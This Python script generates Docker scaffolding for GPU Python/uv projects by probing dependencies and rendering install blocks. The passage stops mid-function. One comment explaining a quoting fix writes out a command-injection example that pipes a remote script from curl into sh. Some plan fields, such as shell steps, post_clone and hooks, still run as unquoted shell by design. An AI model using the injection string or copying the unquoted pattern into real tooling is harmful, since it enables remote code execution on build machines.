#!/usr/bin/env python3
"""Render docker/ scaffolding for a Python + uv project (GPU-only).

Subcommands:
    probe <repo>      Write <repo>/.nautilus/probe.json. Do not render.
    render <repo>     Read probe.json + optional install_plan.json. Write docker/.
    all <repo>        Probe + render in one shot (legacy default).

Bare-positional invocation `python render_base.py <repo>` is treated as `all`
for back-compat with non-agent CLI users.

Detects Python version, CUDA (from torch+cuXXX), and C++-extension packages,
then builds an nvidia/cuda base image. CPU-only projects are not supported.
Only supports uv-managed Python projects; rejects conda/poetry/pipenv setups
that lack a pyproject.toml / uv.lock / requirements.txt.
"""
from __future__ import annotations

import argparse
import json
import re
import shlex
import stat
import sys
from dataclasses import dataclass, field
from pathlib import Path

try:
    import tomllib
except ImportError:  # Python < 3.11
    tomllib = None

DEFAULT_PYTHON = "3.10"
DEFAULT_CUDA = "11.8"
DEFAULT_UBUNTU = "22.04"

# Smallest NVIDIA driver major that supports a given CUDA toolkit (forward-compat).
# Source: https://docs.nvidia.com/cuda/cuda-toolkit-release-notes/
DRIVER_TO_CUDA_MAX = {
    525: "12.0",
    535: "12.2",
    545: "12.3",
    550: "12.4",
    555: "12.6",
    565: "12.7",
    570: "12.8",
    580: "13.0",
}

# Static fallback for offline / rate-limited environments. Auto-discovery via
# Docker Hub API (_query_docker_hub_tags) is the primary path. Format:
#   cuda_minor → (full_patch, cudnn_token, default_ubuntu)
KNOWN_CUDA_TAGS = {
    "11.7": ("11.7.1", "cudnn8", "20.04"),
    "11.8": ("11.8.0", "cudnn8", "22.04"),
    "12.1": ("12.1.1", "cudnn8", "22.04"),
    "12.4": ("12.4.1", "cudnn",  "22.04"),
    "12.8": ("12.8.0", "cudnn",  "22.04"),
}

# Docker Hub API for nvidia/cuda tag discovery (Bug #6 dynamic resolver).
_HUB_API = "https://hub.docker.com/v2/repositories/nvidia/cuda/tags/"
_CACHE_DIR = Path.home() / ".cache" / "nautilus"
_CACHE_TTL_S = 30 * 24 * 3600  # 30 days

SCRIPT_DIR = Path(__file__).resolve().parent
PLUGIN_ROOT = SCRIPT_DIR.parent.parent  # lib/env-generator/ -> lib/ -> plugin root
TEMPLATES_DIR = PLUGIN_ROOT / "templates" / "env-generator"
if not TEMPLATES_DIR.is_dir():
    raise SystemExit(
        f"render_base.py: TEMPLATES_DIR not found: {TEMPLATES_DIR}\n"
        f"Expected layout: templates/env-generator/*.template under plugin root."
    )

TEMPLATE_FILES = [
    ("Dockerfile.template", "Dockerfile"),
    ("entrypoint.sh.template", "entrypoint.sh"),
    ("check_prereqs.sh.template", "check_prereqs.sh"),
    ("docker-compose.headless.yaml.template", "docker-compose.headless.yaml"),
    ("docker-compose.x11.yaml.template", "docker-compose.x11.yaml"),
    ("README.md.template", "README.md"),
]

EXECUTABLE_FILES = {"entrypoint.sh", "check_prereqs.sh"}

FORBIDDEN = {
    "environment.yml": "conda",
    "environment.yaml": "conda",
    "Pipfile": "pipenv",
    "Pipfile.lock": "pipenv",
    "poetry.lock": "poetry",
}


@dataclass
class Probe:
    project_name: str = ""
    python_version: str = DEFAULT_PYTHON
    cuda_version: str = DEFAULT_CUDA
    cudnn_version: str = "cudnn8"
    cuda_variant: str = "runtime"
    ubuntu_version: str = DEFAULT_UBUNTU
    has_uv_lock: bool = False
    has_pyproject: bool = False
    has_setup_py: bool = False
    has_requirements: bool = False
    # Legacy boolean aliases — kept 1-2 versions for back-compat with downstream
    # consumers (probe.json readers); new code should read `quirks` instead.
    has_flash_attn: bool = False
    needs_render_libs: bool = False
    needs_setuptools_pin: bool = False  # sapien/mujoco-py/robosuite need setuptools<81
    # Authoritative list of repo "quirks" that require renderer / install-plan
    # extractor to inject specific install steps. Possible values:
    #   has_flash_attn         — needs --no-build-isolation + devel base
    #   needs_render_libs      — MuJoCo/robosuite needs libegl/libosmesa
    #   needs_setuptools_pin   — sapien/mujoco-py/robosuite/rl-games/isaacgym (pkg_resources users)
    #   needs_devel_base       — derived (cuda_variant == "devel")
    #   needs_vulkan_icd       — sapien/mani_skill (renderer copies NVIDIA Vulkan ICD JSONs)
    #   needs_torch_cuda_arch  — derived from needs_devel_base; sets TORCH_CUDA_ARCH_LIST
    #   is_isaacgym            — IsaacGym repo; renderer overrides Python+CUDA, adds setup.sh + sibling mount
    #   has_third_party_sim    — informational; signals install_plan extractor to consider runtime_mounts
    quirks: list = None  # populated by probe_repo to list[str]
    torch_cuda_detected: bool = False
    cuda_source: str = "default"  # "default" | "torch-pin" | "host-driver"
    cuda_tag_source: str = ""     # "hub-api" | "static-table" | "synthesized"
    # Markdown content discovery (script populates the file list; agent reads contents
    # and fills the classification fields below — see agents/env-generator.md).
    readme_path: str = ""              # repo-relative path to primary README, "" if absent
    markdown_files: list = None        # repo-relative paths of all .md/.rst files (excluding vendored)
    # Pre-existing Dockerfiles shipped by the repo itself. Agent reads these
    # alongside README in Step 2 to mine apt packages, torch index URLs,
    # third-party clones, and post-install commands as InstallationPlan evidence.
    # Empty list = repo doesn't ship docker → fall back to README-only flow.
    # Caller (agent) must skip files that look nautilus-generated (e.g. a prior
    # `docker/Dockerfile` from a previous --force run).
    existing_dockerfiles: list = None  # repo-relative paths of candidate Dockerfiles
    # Classification — owned by env-generator agent, NOT by this script. probe_repo()
    # leaves these as defaults; agent reads markdown semantically, fills these fields,
    # and re-writes probe.json.
    classification: str = "unknown"    # "benchmark" | "policy" | "robot" | "plain" | "unknown"
    classification_reason: str = ""    # one-sentence rationale, ideally quoting README
    classification_confidence: str = "" # see the classification table in skills/dockerize-repo/SKILL.md


def _collect_dep_text(repo: Path) -> str:
    parts: list[str] = []
    for name in ("pyproject.toml", "requirements.txt", "uv.lock", "setup.py", "setup.cfg"):
        p = repo / name
        if p.is_file():
            try:
                parts.append(p.read_text(errors="replace"))
            except OSError:
                pass
    return "\n".join(parts)


def _parse_python_version(text: str) -> str | None:
    m = re.search(r"(?:requires-python|python_requires)\s*=\s*['\"]?\s*>=?\s*(\d+\.\d+)", text)
    return m.group(1) if m else None


def _detect_host_driver_cuda_max() -> str | None:
    """Probe host ``nvidia-smi`` to map driver → CUDA toolkit upper bound.

    Returns ``None`` if nvidia-smi is missing, errors, or returns nothing parseable
    (e.g. CPU-only render host). Caller should fall back to ``DEFAULT_CUDA``.
    """
    import subprocess
    try:
        out = subprocess.check_output(
            ["nvidia-smi", "--query-gpu=driver_version", "--format=csv,noheader"],
            stderr=subprocess.DEVNULL, timeout=5,
        ).decode().strip().splitlines()
        if not out:
            return None
        major = int(out[0].split(".")[0])
    except Exception:
        return None
    eligible = [v for k, v in sorted(DRIVER_TO_CUDA_MAX.items()) if k <= major]
    return eligible[-1] if eligible else None


def _parse_cuda_version(text: str) -> str | None:
    m = re.search(r"\+cu(\d{2,3})", text)
    if not m:
        return None
    raw = m.group(1)
    if len(raw) == 3:
        return f"{raw[0:2]}.{raw[2]}"
    if len(raw) == 2:
        return f"{raw[0]}.{raw[1]}"
    return None


def _find_markdown_files(repo: Path, max_files: int = 200) -> tuple[str, list[str]]:
    """Discover all markdown files under repo (relative paths), pick a primary README.

    Skips vendored / build / cache directories where docs are usually irrelevant noise.
    """
    SKIP_DIRS = {".git", "node_modules", "__pycache__", ".venv", "venv",
                 "dist", "build", ".tox", "third_party", "third-party", "vendor",
                 ".pytest_cache", ".mypy_cache", ".ruff_cache", "site-packages",
                 ".nautilus"}
    SUFFIXES = {".md", ".rst"}
    found: list[str] = []
    for path in repo.rglob("*"):
        if len(found) >= max_files:
            break
        try:
            _is_file = path.is_file()
        except (PermissionError, OSError):
            continue
        if not _is_file or path.suffix.lower() not in SUFFIXES:
            continue
        if any(part in SKIP_DIRS for part in path.relative_to(repo).parts):
            continue
        found.append(str(path.relative_to(repo)).replace("\\", "/"))
    found.sort()

    readme = ""
    for cand in ("README.md", "README.rst", "README.MD", "Readme.md", "readme.md", "README"):
        if (repo / cand).is_file():
            readme = cand
            break
    if not readme and found:
        for f in found:
            if "/" not in f:
                readme = f
                break
    return readme, found


def _find_existing_dockerfiles(repo: Path) -> list[str]:
    """Return repo-relative paths of pre-existing Dockerfiles shipped by the repo.

    Searches a small set of conventional locations (root, ``docker/``,
    ``.devcontainer/``) — not a full rglob — because Dockerfiles vendored deep
    inside subprojects are usually irrelevant to the top-level env. Skips files
    whose first 5 lines look nautilus-generated (so re-runs after `--force`
    don't loop our own output back as evidence).
    """
    candidates: list[Path] = []
    for pat in ("Dockerfile", "Dockerfile.*", "*.Dockerfile"):
        candidates.extend(sorted(repo.glob(pat)))
        candidates.extend(sorted((repo / "docker").glob(pat)))
    devcontainer = repo / ".devcontainer" / "Dockerfile"
    if devcontainer.is_file():
        candidates.append(devcontainer)

    out: list[str] = []
    seen: set[str] = set()
    for p in candidates:
        if not p.is_file():
            continue
        rel = str(p.relative_to(repo)).replace("\\", "/")
        if rel in seen:
            continue
        # Skip files that look nautilus-generated — match the comment our
        # Dockerfile.template ships with.
        try:
            head = "".join(p.open().readlines()[:5])
        except OSError:
            continue
        if "uv-managed Python environment" in head:
            continue
        seen.add(rel)
        out.append(rel)
    return out


def probe_repo(repo: Path) -> Probe:
    p = Probe()
    p.markdown_files = []
    p.quirks = []
    p.existing_dockerfiles = []
    p.project_name = repo.resolve().name
    p.has_pyproject = (repo / "pyproject.toml").is_file()
    p.has_uv_lock = (repo / "uv.lock").is_file()
    p.has_setup_py = (repo / "setup.py").is_file()
    p.has_requirements = (repo / "requirements.txt").is_file()
    p.readme_path, p.markdown_files = _find_markdown_files(repo)
    p.existing_dockerfiles = _find_existing_dockerfiles(repo)

    if p.has_pyproject and tomllib is not None:
        try:
            data = tomllib.loads((repo / "pyproject.toml").read_text())
            name = data.get("project", {}).get("name")
            if name:
                p.project_name = str(name)
        except Exception:
            pass

    dep_text = _collect_dep_text(repo)

    py = _parse_python_version(dep_text)
    if py:
        p.python_version = py

    cuda = _parse_cuda_version(dep_text)
    if cuda:
        p.cuda_version = cuda
        p.torch_cuda_detected = True
        p.cuda_source = "torch-pin"
    else:
        host_max = _detect_host_driver_cuda_max()
        if host_max is not None:
            p.cuda_version = host_max
            p.cuda_source = "host-driver"

    try:
        major = int(p.cuda_version.split(".")[0])
        p.cudnn_version = "cudnn9" if major >= 12 else "cudnn8"
    except (ValueError, IndexError):
        p.cudnn_version = "cudnn8"

    if re.search(r"flash[-_]attn|\bapex\b|mamba[-_]ssm", dep_text, re.IGNORECASE):
        p.cuda_variant = "devel"
    if re.search(r"flash[-_]attn", dep_text, re.IGNORECASE):
        p.has_flash_attn = True
        p.quirks.append("has_flash_attn")

    if re.search(r"mujoco|robosuite|gymnasium|panda3d", dep_text, re.IGNORECASE):
        p.needs_render_libs = True
        p.quirks.append("needs_render_libs")

    # pkg_resources users break with setuptools>=81 (sapien/mujoco-py/robosuite/rl-games/isaacgym)
    if re.search(r"\bsapien\b|mujoco.?py|robosuite|rl.?games|isaacgym", dep_text, re.IGNORECASE):
        p.needs_setuptools_pin = True
        p.quirks.append("needs_setuptools_pin")

    if p.cuda_variant == "devel":
        p.quirks.append("needs_devel_base")
        # CUDA C++ extension builds (flash-attn / apex / mamba-ssm / curobo / pytorch3d)
        # need TORCH_CUDA_ARCH_LIST so PyTorch builds for the right SM.
        p.quirks.append("needs_torch_cuda_arch")

    # P1-3 fix: JAX-primary repo detection. tier1 smoke previously assumed torch
    # and reported torch_cuda=fail for JAX-primary repos (loco-mujoco) — even
    # though JAX cuda was working — because torch was a peripheral dep without
    # cuda wheels. Quirk lets smoke_test.py branch its tier1 probe.
    #
    # Detection: presence of flax / optax / jaxlib is a strong JAX-ecosystem
    # signal (those packages exist ONLY for JAX users; no torch counterpart).
    # We also fall back to "has_jax AND not has_torch" for the pure JAX case.
    has_torch = bool(re.search(r"\btorch\b|\bpytorch\b", dep_text, re.IGNORECASE))
    has_jax = bool(re.search(r"\bjax\b|\bjaxlib\b", dep_text, re.IGNORECASE))
    has_jax_ecosystem = bool(re.search(r"\bflax\b|\boptax\b", dep_text, re.IGNORECASE))
    if has_jax_ecosystem or (has_jax and not has_torch):
        p.quirks.append("is_jax_repo")

    # SAPIEN-family Vulkan rendering — needs NVIDIA ICD JSONs + libvulkan apt deps.
    # ManiSkill3 verified against driver 570 / cuda:12.8-runtime; without these
    # files SAPIEN's RenderSystem(cuda) raises 'Failed to find a supported physical
    # device "cuda:0"' even though nvidia-smi works.
    if re.search(r"\bsapien\b|mani.?skill", dep_text, re.IGNORECASE):
        p.quirks.append("needs_vulkan_icd")

    # IsaacGym Preview 4: closed-source sibling-mounted dep that locks the env stack.
    # Renderer takes over the whole base-image / Python / mount chain when this fires.
    if re.search(r"\bisaacgym\b", dep_text, re.IGNORECASE):
        p.quirks.append("is_isaacgym")
        # IsaacGym Preview 4 requires this exact stack — override anything we
        # detected from pyproject. CLI overrides (--python / --cuda) still win.
        p.python_version = "3.8"
        p.cuda_version = "11.8"
        p.cudnn_version = "cudnn8"
        p.cuda_variant = "runtime"
        p.ubuntu_version = "20.04"
        # Drop needs_devel_base + needs_torch_cuda_arch if they were synthesised
        # before is_isaacgym fired — IsaacGym ships pre-built wheels, no C++ ext build.
        for q in ("needs_devel_base", "needs_torch_cuda_arch"):
            if q in p.quirks:
                p.quirks.remove(q)

    # Third-party sim pinned via @rev (robosuite@v1.5.2, coppeliasim@..., etc.) —
    # informational only; signals InstallationPlan extractor that this dep may
    # need a runtime_mount rather than a build-time clone.
    if re.search(
        r"(robosuite|gymnasium-robotics|coppeliasim|robocasa)\s*@\s*[\w.]+",
        dep_text, re.IGNORECASE,
    ):
        p.quirks.append("has_third_party_sim")

    return p


def write_probe_json(p: Probe, repo: Path) -> Path:
    """Persist the Probe to <repo>/.nautilus/probe.json as the single source of truth.

    Downstream consumers (env-generator agent, benchmark-generator, policy-generator,
    capture_spec) must read THIS file rather than re-scanning dep files. The
    env-generator agent updates the classification* fields after reading markdown
    files semantically and re-writes probe.json.
    """
    out_dir = repo / ".nautilus"
    out_dir.mkdir(parents=True, exist_ok=True)
    out = out_dir / "probe.json"
    payload = {
        "project_name": p.project_name,
        "python_version": p.python_version,
        "cuda_version": p.cuda_version,
        "cudnn_version": p.cudnn_version,
        "cuda_variant": p.cuda_variant,
        "ubuntu_version": p.ubuntu_version,
        "has_uv_lock": p.has_uv_lock,
        "has_pyproject": p.has_pyproject,
        "has_setup_py": p.has_setup_py,
        "has_requirements": p.has_requirements,
        # Legacy aliases — drop in a future cleanup once all readers migrated to quirks
        "has_flash_attn": p.has_flash_attn,
        "needs_render_libs": p.needs_render_libs,
        "needs_setuptools_pin": p.needs_setuptools_pin,
        # Authoritative
        "quirks": list(p.quirks or []),
        "torch_cuda_detected": p.torch_cuda_detected,
        "cuda_source": p.cuda_source,
        "cuda_tag_source": p.cuda_tag_source,
        "readme_path": p.readme_path,
        "markdown_files": list(p.markdown_files or []),
        "existing_dockerfiles": list(p.existing_dockerfiles or []),
        "classification": p.classification,
        "classification_reason": p.classification_reason,
        "classification_confidence": p.classification_confidence,
    }
    out.write_text(json.dumps(payload, indent=2, sort_keys=True) + "\n")
    return out


def read_probe_json(repo: Path) -> dict | None:
    """Load <repo>/.nautilus/probe.json if present; return None if absent or unreadable."""
    p = repo / ".nautilus" / "probe.json"
    if not p.is_file():
        return None
    try:
        return json.loads(p.read_text())
    except (OSError, ValueError):
        return None


def read_install_plan_json(repo: Path) -> dict | None:
    """Load <repo>/.nautilus/install_plan.json if present; return None otherwise.

    The plan is written by the dockerize-repo skill after reading README + markdown
    (see skills/dockerize-repo/references/install-plan.md). When absent, the
    renderer falls back to the legacy Option A / Option C heuristic from probe alone.
    """
    p = repo / ".nautilus" / "install_plan.json"
    if not p.is_file():
        return None
    try:
        return json.loads(p.read_text())
    except (OSError, ValueError):
        return None


def _probe_from_dict(d: dict) -> Probe:
    """Reconstruct Probe from probe.json (used by `render` subcommand)."""
    p = Probe()
    for fld in (
        "project_name", "python_version", "cuda_version", "cudnn_version",
        "cuda_variant", "ubuntu_version", "has_uv_lock", "has_pyproject",
        "has_setup_py", "has_requirements", "has_flash_attn", "needs_render_libs",
        "needs_setuptools_pin", "torch_cuda_detected", "cuda_source",
        "cuda_tag_source", "readme_path", "classification",
        "classification_reason", "classification_confidence",
    ):
        if fld in d:
            setattr(p, fld, d[fld])
    p.quirks = list(d.get("quirks") or [])
    p.markdown_files = list(d.get("markdown_files") or [])
    p.existing_dockerfiles = list(d.get("existing_dockerfiles") or [])
    return p


def check_forbidden(repo: Path) -> list[str]:
    return [f"{f} ({tool})" for f, tool in FORBIDDEN.items() if (repo / f).is_file()]


def _slug(name: str) -> str:
    return re.sub(r"[^a-z0-9-]+", "-", name.lower()).strip("-") or "app"


_TAG_PATTERN = re.compile(
    r"^(?P<patch>\d+\.\d+\.\d+)-(?P<cudnn>cudnn\d?)-"
    r"(?P<variant>runtime|devel)-ubuntu(?P<ubuntu>\d+\.\d+)$"
)


def _query_docker_hub_tags(cuda_minor: str, timeout: float = 10.0) -> list[str]:
    """Fetch all ``nvidia/cuda`` tags whose name starts with ``<cuda_minor>.``.

    Cached at ``~/.cache/nautilus/cuda_tags_<minor>.json`` for 30 days.
    Raises on network failure — caller is expected to fall back.
    """
    import time
    import urllib.request

    _CACHE_DIR.mkdir(parents=True, exist_ok=True)
    cache_path = _CACHE_DIR / f"cuda_tags_{cuda_minor}.json"
    if cache_path.is_file() and time.time() - cache_path.stat().st_mtime < _CACHE_TTL_S:
        try:
            return json.loads(cache_path.read_text())
        except Exception:
            pass
    tags: list[str] = []
    url = f"{_HUB_API}?page_size=100&name={cuda_minor}"
    while url:
        req = urllib.request.Request(url, headers={"User-Agent": "nautilus-render/1.0"})
        with urllib.request.urlopen(req, timeout=timeout) as r:
            data = json.loads(r.read().decode())
        tags.extend(t["name"] for t in data.get("results", []))
        url = data.get("next")
    cache_path.write_text(json.dumps(tags))
    return tags


def _resolve_cuda_tag(cuda_minor: str, variant: str, ubuntu: str) -> tuple[str, str]:
    """Resolve ``cuda_minor`` → (full_tag, source).

    source ∈ {"hub-api", "static-table", "synthesized"}.
    """
    try:
        tags = _query_docker_hub_tags(cuda_minor)
    except Exception:
        tags = []
    if tags:
        cudnn_rank = {"cudnn": 2, "cudnn9": 1, "cudnn8": 0}
        candidates = []
        for t in tags:
            m = _TAG_PATTERN.match(t)
            if (
                m
                and m["patch"].startswith(f"{cuda_minor}.")
                and m["variant"] == variant
                and m["ubuntu"] == ubuntu
            ):
                candidates.append((m["patch"], cudnn_rank.get(m["cudnn"], -1), t))
        if candidates:
            candidates.sort(reverse=True)
            return candidates[0][2], "hub-api"
    if cuda_minor in KNOWN_CUDA_TAGS:
        patch, cudnn, default_ub = KNOWN_CUDA_TAGS[cuda_minor]
        ub = ubuntu if ubuntu and ubuntu != DEFAULT_UBUNTU else default_ub
        return f"{patch}-{cudnn}-{variant}-ubuntu{ub}", "static-table"
    return f"{cuda_minor}.0-cudnn8-{variant}-ubuntu{ubuntu}", "synthesized"


def _compute_base_image(p: Probe) -> str:
    tag, source = _resolve_cuda_tag(p.cuda_version, p.cuda_variant, p.ubuntu_version)
    p.cuda_tag_source = source
    return f"nvidia/cuda:{tag}"


# ============================================================================
# Install-block rendering — replaces _select_install_strategy / _OPTION_A_BLOCK
# ============================================================================

def _legacy_install_block(p: Probe) -> str:
    """Emit the install block using only structured probe (no install_plan).

    Equivalent to the pre-refactor Option A (uv.lock present) / Option C (no lock)
    heuristic. Honors `needs_setuptools_pin` quirk.
    """
    lines: list[str] = []
    quirks = set(p.quirks or [])

    if "needs_setuptools_pin" in quirks:
        lines.append(
            '# pin setuptools<81 — sapien/robosuite/etc import pkg_resources '
            'which setuptools>=81 removed.'
        )
        lines.append(
            'RUN uv pip install "setuptools>=62.3,<81" --index-strategy unsafe-best-match'
        )

    if p.has_uv_lock:
        lines.append("# --- Option A: uv.lock exists (preferred) ---")
        lines.append("WORKDIR /build")
        lines.append("COPY pyproject.toml uv.lock ./")
        lines.append("# If workspace members exist, copy their pyproject.toml too:")
        lines.append("# COPY packages/<pkg>/pyproject.toml packages/<pkg>/")
        lines.append(
            "RUN uv sync --frozen --no-install-project --active --index-strategy unsafe-best-match"
        )
    elif p.has_pyproject and p.has_setup_py:
        lines.append(
            "# --- Option C: pyproject.toml / setup.py (no lockfile — deps resolved at build time) ---"
        )
        lines.append("WORKDIR /build")
        lines.append("COPY pyproject.toml setup.py ./")
        lines.append("RUN uv pip install . --index-strategy unsafe-best-match")
    elif p.has_pyproject:
        lines.append("# --- Option C: pyproject.toml without lock (less reproducible) ---")
        lines.append("WORKDIR /build")
        lines.append("COPY pyproject.toml ./")
        lines.append("RUN uv pip install . --index-strategy unsafe-best-match")
    elif p.has_requirements:
        lines.append("# --- Option C': requirements.txt only ---")
        lines.append("WORKDIR /build")
        lines.append("COPY requirements.txt ./")
        lines.append(
            "RUN uv pip install -r requirements.txt --index-strategy unsafe-best-match"
        )

    return "\n".join(lines)


def _plan_install_block(plan: dict, p: Probe) -> str:
    """Render install block from InstallationPlan + probe quirks.

    See skills/dockerize-repo/references/install-plan.md for the schema.
    """
    lines: list[str] = []
    system_apt = set(plan.get("system_apt_packages") or [])

    # When any uv-driven step is present, set up a build context so uv has
    # pyproject.toml / uv.lock / requirements.txt to read. Only COPY files
    # we know exist (probe checked) so Dockerfile doesn't fail at COPY.
    needs_build_dir = any(
        step.get("kind") in ("uv_sync", "uv_pip_install")
        for step in plan.get("installation_steps") or []
    )
    if needs_build_dir:
        copy_args: list[str] = []
        if p.has_pyproject:
            copy_args.append("pyproject.toml")
        if p.has_uv_lock:
            copy_args.append("uv.lock")
        if p.has_requirements:
            copy_args.append("requirements.txt")
        if p.has_setup_py:
            copy_args.append("setup.py")
        if copy_args:
            lines.append("WORKDIR /build")
            lines.append(f"COPY {' '.join(copy_args)} ./")

    # third_party_clones rendered before installation_steps so installs can
    # reference /opt/third_party/X paths.
    for clone in plan.get("third_party_clones") or []:
        url = clone["url"]
        dest = clone["dest"]
        commit = clone.get("commit")
        # Quoted, like the `git_clone` installation step below. These two
        # branches render the same command from the same kind of data and
        # only one of them was hardened; this one interpolated a url, a
        # dest and a commit straight into a `RUN` line, so any shell
        # metacharacter in an install plan became a command executed during
        # `docker build`.
        #
        # The plan is generated from a repository the tool was pointed at,
        # which is the whole point of the generator and also means its
        # contents are not the operator's. A `dest` of
        # `x; curl https://…/p.sh | sh` runs on the machine doing the build.
        #
        # `post_clone` below stays unquoted deliberately -- it is a shell
        # command by definition, the same contract as the `shell` step kind,
        # which says so in its own comment. That distinction is what makes
        # the absence of quoting here an oversight rather than a choice.
        if commit:
            lines.append(
                f"RUN git clone {shlex.quote(url)} {shlex.quote(dest)} "
                f"&& (cd {shlex.quote(dest)} && git checkout {shlex.quote(commit)})"
            )
        else:
            lines.append(f"RUN git clone {shlex.quote(url)} {shlex.quote(dest)}")
        if clone.get("post_clone"):
            lines.append(f"RUN {clone['post_clone']}")

    for step in plan.get("installation_steps") or []:
        kind = step.get("kind")
        if kind == "uv_sync":
            # P1-9 fix: ensure --active is always present so `uv sync` writes
            # into the pre-existing /opt/venv (created earlier in Dockerfile)
            # instead of creating a nested /build/.venv that subsequent COPY
            # / WORKDIR steps don't see. Without --active uv sync silently
            # picks the local .venv (or creates one), breaking torch imports
            # at smoke tier 1 for any uv-based plan.
            step_args = list(step.get("args") or [])
            if "--active" not in step_args:
                step_args.insert(0, "--active")
            # Every resolving uv line carries --index-strategy unsafe-best-match:
            # robot-learning stacks routinely pull one package from PyPI and the
            # next from a CUDA or nightly index, and uv's default first-index
            # strategy resolves those to "not found". `_legacy_install_block` and
            # Dockerfile.template already do this; a plan-driven sync that did not
            # was the one path where the rule silently stopped applying. A no-op
            # under --frozen, correct everywhere else.
            if "--index-strategy" not in step_args:
                step_args += ["--index-strategy", "unsafe-best-match"]
            args = " ".join(shlex.quote(a) for a in step_args)
            lines.append(f"RUN uv sync {args}".rstrip())
        elif kind == "uv_pip_install":
            # shlex.quote each arg so values like `setuptools>=62.3,<81` aren't
            # mangled by /bin/sh treating `<` as input redirection.
            args = " ".join(shlex.quote(a) for a in (step.get("args") or []))
            if args:
                lines.append(
                    f"RUN uv pip install {args} --index-strategy unsafe-best-match"
                )
        elif kind == "apt_install":
            pkgs = [pk for pk in (step.get("pkgs") or []) if pk not in system_apt]
            if not pkgs:
                continue
            pkgs_str = " ".join(shlex.quote(p) for p in pkgs)
            lines.append(
                f"RUN apt-get update && apt-get install -y {pkgs_str} && rm -rf /var/lib/apt/lists/*"
            )
        elif kind == "git_clone":
            url = step["url"]
            dest = step["dest"]
            commit = step.get("commit")
            if commit:
                lines.append(
                    f"RUN git clone {shlex.quote(url)} {shlex.quote(dest)} "
                    f"&& (cd {shlex.quote(dest)} && git checkout {shlex.quote(commit)})"
                )
            else:
                lines.append(f"RUN git clone {shlex.quote(url)} {shlex.quote(dest)}")
        elif kind == "shell":
            # `cmd` is intentionally passed through unquoted — author owns its shell semantics.
            lines.append(f"RUN {step['cmd']}")
        else:
            lines.append(f"# WARNING: unknown InstallStep kind {kind!r} — skipped")

    if not lines:
        # Plan present but contained nothing renderable — fall back to legacy
        return _legacy_install_block(p)
    return "\n".join(lines)


def _render_install_block(plan: dict | None, p: Probe) -> str:
    """Public entry point. Falls back to legacy heuristic when plan is None."""
    if plan is None:
        return _legacy_install_block(p)
    return _plan_install_block(plan, p)


def _render_post_install_hook(plan: dict | None) -> str:
    """Emit the entrypoint.sh first-run hook block.

    Wraps post_install_hooks[when=first_run] in a sentinel guard and appends
    every-run hooks unconditionally. Returns empty string when plan is absent
    or has no hooks (template's {{POST_INSTALL_HOOK}} resolves to nothing).
    """
    if plan is None:
        return ""
    hooks = plan.get("post_install_hooks") or []
    if not hooks:
        return ""

    first_run = [h["cmd"] for h in hooks if h.get("when", "first_run") == "first_run"]
    every_run = [h["cmd"] for h in hooks if h.get("when") == "every_run"]

    parts: list[str] = []
    if first_run:
        parts.append('if [ ! -f /tmp/.nautilus.first-run ]; then')
        for cmd in first_run:
            parts.append(f"    {cmd}")
        parts.append("    touch /tmp/.nautilus.first-run")
        parts.append("fi")
    for cmd in every_run:
        parts.append(cmd)
    return "\n".join(parts)


# ============================================================================
# Template rendering
# ============================================================================

DEFAULT_ISAACGYM_COMMUNITY_IMAGE = "uvarc/isaacgym:1.0.preview4-cuda11"


def _render_vulkan_block(p: Probe) -> str:
    """Apt + ICD-JSON COPY block. Empty when needs_vulkan_icd quirk is absent.

    The wide apt list (mesa-vulkan-drivers, libegl1, libosmesa6, ...) lets the
    NVIDIA ICD's vk_icdNegotiateLoaderICDInterfaceVersion succeed against
    Ubuntu 22.04 vulkan-loader 1.3.204 with host driver 570+. Verified:
    ManiSkill3 + SAPIEN 3.0.x on cuda:12.8-runtime + driver 570.211.01.
    """
    if "needs_vulkan_icd" not in (p.quirks or []):
        return ""
    return (
        "# -----------------------------------------------------------------------------\n"
        "# Vulkan ICD: SAPIEN/ManiSkill family\n"
        "# -----------------------------------------------------------------------------\n"
        "RUN apt-get update && apt-get install -y --no-install-recommends \\\n"
        "    libvulkan1 vulkan-tools libvulkan-dev mesa-vulkan-drivers \\\n"
        "    libegl1 libegl-mesa0 libosmesa6 \\\n"
        "    libjpeg-dev libpng-dev xvfb \\\n"
        "    libxrandr2 libxcursor1 libxdamage1 libxi6 libxtst6 \\\n"
        " && rm -rf /var/lib/apt/lists/*\n"
        "COPY docker/nvidia_icd.json /usr/share/vulkan/icd.d/nvidia_icd.json\n"
        "COPY docker/nvidia_layers.json /etc/vulkan/implicit_layer.d/nvidia_layers.json"
    )


def _render_torch_cuda_arch_block(p: Probe) -> str:
    """ENV TORCH_CUDA_ARCH_LIST + CUDA_HOME. Empty when quirk absent.

    Triggered by needs_torch_cuda_arch (auto-set when needs_devel_base fires).
    Without this, JIT-compiled CUDA extensions (curobo / flash-attn / mamba-ssm)
    fall back to the runtime card's compute capability and may emit warnings or
    fail when re-deployed on a different SM.
    """
    if "needs_torch_cuda_arch" not in (p.quirks or []):
        return ""
    return (
        "# CUDA C++ extension build environment (auto-set when devel base detected)\n"
        "ENV CUDA_HOME=/usr/local/cuda\n"
        'ENV TORCH_CUDA_ARCH_LIST="7.0;7.5;8.0;8.6;8.9;9.0+PTX"'
    )


def render_file(template_text: str, p: Probe, plan: dict | None = None) -> str:
    text = template_text

    slug = _slug(p.project_name)
    # Python import name: project slug with `-` → `_`. Used by install.md for
    # the editable-install sanity check and by setup.sh for the post-up smoke.
    import_name = re.sub(r"[^A-Za-z0-9]+", "_", p.project_name).strip("_") or slug.replace("-", "_")

    # Plan-driven slots (no-op if template lacks the placeholder)
    install_block = _render_install_block(plan, p)
    post_install_hook = _render_post_install_hook(plan)

    # Plan-aware EXTRA_APT_PACKAGES (system_apt_packages joins existing rendering libs)
    # P1-8 fix: subtract Dockerfile.template:16-17 hardcoded base set so we
    # don't emit duplicate `apt-get install -y curl ... libgl1 libgl1` entries.
    # apt swallows duplicates silently but the noise inflates the build log
    # and the Dockerfile diff. The base set is intentionally inlined here as
    # a constant — extracting it from Dockerfile.template at render time would
    # add a parser dependency for trivial gain.
    _DOCKERFILE_BASE_APT_PKGS = frozenset({
        "curl", "wget", "tar", "procps", "bzip2", "ca-certificates",
        "git", "build-essential", "cmake", "unzip", "tmux",
        "ffmpeg", "libgl1-mesa-glx", "libglib2.0-0",
    })
    extra_apt_pkgs = []
    if plan and plan.get("system_apt_packages"):
        extra_apt_pkgs.extend(
            pkg for pkg in plan["system_apt_packages"]
            if pkg not in _DOCKERFILE_BASE_APT_PKGS
        )

    replacements = {
        "{{PROJECT_NAME}}": slug,
        "{{PYTHON_IMPORT_NAME}}": import_name,
        "{{BASE_IMAGE}}": _compute_base_image(p),
